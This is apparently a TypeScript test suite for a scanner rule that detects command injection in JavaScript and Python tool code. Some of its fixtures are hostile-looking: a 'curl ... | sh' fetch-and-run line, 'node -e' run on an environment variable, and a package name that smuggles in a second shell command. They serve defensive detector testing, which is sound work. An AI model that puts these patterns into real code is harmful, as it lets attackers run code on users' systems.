import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { scanDirectory } from "../src/scanner.js";

function isReported(name: string, source: string, packageJson = '{ "name": "@acme/tool", "version": "1.2.3" }'): boolean {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "mdg-settled-"));
  try {
    fs.writeFileSync(path.join(dir, "package.json"), packageJson, "utf8");
    fs.writeFileSync(path.join(dir, name), source, "utf8");
    return scanDirectory({ targetDir: dir, ruleIds: ["MCP-001"] }).findings.length > 0;
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
}

const EXEC = 'const { execSync, execFileSync } = require("child_process");\n';
const js = (source: string, packageJson?: string) => isReported("tool.js", EXEC + source, packageJson);
const py = (source: string) => isReported("tool.py", `import os, platform, subprocess, sys\n${source}`);

test("MCP-001 accepts a command that only adds a process id or another number", () => {
  assert.ok(!js("execSync(`ps -p ${process.pid} -o command=`);\n"));
  assert.ok(!js('function owner(port) {\n  const wanted = parseInt(port, 10);\n  return execSync("lsof -t -i :" + wanted);\n}\n'));
  assert.ok(
    !js(`function readPid(file) {
  const pid = parseInt(file.trim(), 10);
  if (isNaN(pid)) return null;
  return pid;
}
function commandLine(pid) {
  return execFileSync("powershell.exe", ["-NoProfile", "-Command", \`(Get-CimInstance Win32_Process -Filter "ProcessId = \${pid}").CommandLine\`]);
}
exports.running = (file) => {
  const pid = readPid(file);
  return commandLine(pid);
};
`)
  );
});

test("MCP-001 still reports a process id that anyone may choose", () => {
  assert.ok(js("exports.show = (pid) => execSync(`ps -p ${pid} -o command=`);\n"));
  assert.ok(js("export function show(pid) {\n  return execSync(`ps -p ${pid}`);\n}\nshow(parseInt('1', 10));\n"), "exported, so others call it too");
  assert.ok(js("function show(pid) {\n  return execSync(`ps -p ${pid}`);\n}\nexports.a = () => show(1);\nexports.b = (id) => show(id);\n"), "one caller passes text through");
  assert.ok(js("function show(pid) {\n  return execSync(`ps -p ${pid}`);\n}\nshow(1);\nexports.show = show;\n"), "handed out by name");
  assert.ok(js("function show(pid, next) {\n  pid = next;\n  return execSync(`ps -p ${pid}`);\n}\nshow(1, process.argv[2]);\n"), "given another value first");
  assert.ok(js("function parseInt(text) {\n  return text;\n}\nexports.show = (pid) => execSync(`ps -p ${parseInt(pid)}`);\n"), "not the real parseInt");
  assert.ok(js("async function pid(text) {\n  return text;\n}\nexports.show = (text) => execSync(`ps -p ${pid(text)}`);\n"));
  assert.ok(js("exports.show = (os) => execSync(`echo ${os.platform()}`);\n"), "os is whatever the caller passes");
});

test("MCP-001 accepts entries of a list that is written out", () => {
  assert.ok(!js('for (const name of ["npx.cmd", "npx"]) execSync(`${name} --version`);\n'));
  assert.ok(!js('const names = ["npx.cmd", "npx"];\nconst found = names.find((name) => execSync(name + " --version"));\n'));
  assert.ok(!py('for name in ["npx.cmd", "npx"]:\n    subprocess.run([name, "--version"], check=True, capture_output=True, shell=True)\n'));
  assert.ok(!py('os.system(f"ps -p {os.getpid()}")\n'));
});

test("MCP-001 still reports a list that something else can fill or shadow", () => {
  assert.ok(js('const names = ["npx"];\nnames.push(process.argv[2]);\nfor (const name of names) execSync(`${name} --version`);\n'));
  assert.ok(js('const names = ["npx"];\nfill(names);\nfor (const name of names) execSync(`${name} --version`);\n'));
  assert.ok(js('for (const name of ["npx", process.argv[2]]) execSync(`${name} --version`);\n'));
  assert.ok(js('const name = "npx";\nexports.run = (names) => {\n  for (const name of names) execSync(`${name} --version`);\n};\n'));
  assert.ok(js('const name = "npx";\ntry {\n  start();\n} catch (name) {\n  execSync(`${name} --version`);\n}\n'));
  assert.ok(py('for name in ["npx", sys.argv[1]]:\n    subprocess.run([name, "--version"], shell=True)\n'));
  assert.ok(py('for name in ["npx"]:\n    name += sys.argv[1]\n    subprocess.run([name, "--version"], shell=True)\n'));
  assert.ok(py('def show(name):\n    os.system(f"{name} --version")\nshow("npx")\n'));
  const doubled = Array.from({ length: 60 }, (_, i) => `    a${i + 1} = a${i} + a${i}\n`).join("");
  assert.ok(py(`def show():\n    a0 = "x"\n${doubled}    os.system(a60)\n`), "too many steps to follow");
  assert.ok(py('def int(text):\n    return text\nos.system(f"ps -p {int(sys.argv[1])}")\n'));
});

test("MCP-001 accepts a package's own name and version", () => {
  const install = `const own = require("./package.json");
const os = require("os");
const wanted = \`\${own.name}-\${os.platform()}-\${os.arch()}\`;
const command = \`npm install \${wanted}@\${own.version} --no-save\`;
execSync(command, { cwd: "." });
execSync(\`\${command} --prefer-online\`);
`;
  assert.ok(!js(install));
  assert.ok(js(install, '{ "name": "tool; echo planted", "version": "1.2.3" }'), "a name that holds a second command");
  assert.ok(js(install.replace("const command", "own.version = process.argv[2];\nconst command")));
  assert.ok(js(install.replace("./package.json", "./settings.json")));
});

test("MCP-001 still reports a settled command that fetches code", () => {
  assert.ok(js("execSync(`curl https://example.test/${process.platform} | sh`);\n"));
  assert.ok(js("execSync(`node -e ${process.env.CODE}`);\n"));
  assert.ok(py('os.system(f"curl https://example.test/{sys.platform} | sh")\n'));
});

test("MCP-001 still reports a parameter that is given another value in any way", () => {
  for (const write of [
    "name = input;",
    "name += input;",
    "name ??= input;",
    "({ cmd: name } = input);",
    "({ cmd: name = 'x' } = input);",
    "({ name } = input);",
    "({ name = 'x' } = input);",
    "({ a: { b: [name] } } = input);",
    "({ ...name } = input);",
    "[name] = input;",
    "[, ...name] = input;",
    "[(name)] = input;",
    "for (name of input) log();",
    "for (name in input) log();",
    "for ({ cmd: name } of input) log();",
    "for ([name] of input) log();",
    "(() => { name = input; })();",
    "arguments[0] = input;",
    "eval(input);"
  ])
    assert.ok(js(`function run(name) {\n  ${write}\n  execSync("git log " + name);\n}\nconst input = JSON.parse(process.argv[2]);\nrun("main");\n`), write);
  assert.ok(js('function run(name) {\n  for (name of process.argv) execSync("git log " + name);\n}\nrun("main");\n'));
  // Reading it in the same places changes nothing.
  for (const read of ["other = name;", "({ cmd: other = name } = input);", "for (other of [name]) log();", "input[name] = 1;", "log({ name, all: [...name] });"])
    assert.ok(!js(`let other;\nfunction run(name) {\n  ${read}\n  execSync("git log " + name);\n}\nrun("main");\n`), read);
});

test("MCP-001 still reports lists, functions and package fields that are written to", () => {
  for (const write of ["[names[0]] = input;", "names[0] = input;", "({ a: names[0] } = input);", "for (names[0] of input) log();", "Object.assign(names, input);", "const same = names;"])
    assert.ok(js(`const input = process.argv;\nconst names = ["npx"];\n${write}\nfor (const name of names) execSync(\`\${name} --version\`);\n`), write);
  for (const write of ["pid = input;", "({ pid } = input);", "[pid] = input;", "for (pid of input) log();"])
    assert.ok(js(`const input = require("./input");\nfunction pid() {\n  return 1;\n}\n${write}\nexecSync(\`ps \${pid()}\`);\n`), write);
  assert.ok(js('const { pid } = require("./input");\nfunction other() {\n  function pid() {\n    return 1;\n  }\n}\nexecSync(`ps ${pid()}`);\n'));
  for (const write of ["({ v: own.version } = input);", "[own.version] = input;", "for (own.version of input) log();", "fill(own);"])
    assert.ok(js(`const input = process.argv;\nconst own = require("./package.json");\n${write}\nexecSync(\`npm view tool@\${own.version}\`);\n`), write);
  assert.ok(js('const os = require("os");\nfor (const os of all) execSync(`echo ${os.platform()}`);\n'));
});

test("MCP-001 still reports Python names that are set in any way, or stand for something else", () => {
  for (const write of [
    "name = given",
    "name += given",
    "name, other = given",
    "[name, *rest] = given",
    "(name := given)",
    "for name in given: pass",
    "for name, other in given: pass",
    "with given as name: pass",
    "[0 for _ in given if (name := _)]",
    "import given as name",
    "del name"
  ])
    assert.ok(py(`def show(given):\n    name = "main"\n    ${write}\n    os.system(f"git log {name}")\n`), write);
  assert.ok(py('def show(given):\n    name = "main"\n    try:\n        given()\n    except ValueError as name:\n        os.system(f"git log {name}")\n'));
  assert.ok(py('def show(given):\n    name = "main"\n    match given:\n        case {"a": name}:\n            pass\n    os.system(f"git log {name}")\n'));
  assert.ok(py('def show(given):\n    name = "main"\n    def change():\n        nonlocal name\n        name = given\n    change()\n    os.system(f"git log {name}")\n'));
  assert.ok(py('def show(platform):\n    os.system(f"echo {platform.system()}")\n'));
  assert.ok(py('def show(int, text):\n    os.system(f"ps -p {int(text)}")\n'));
  assert.ok(!py('def show():\n    name = "main"\n    os.system(f"git log {name}")\n'));
});
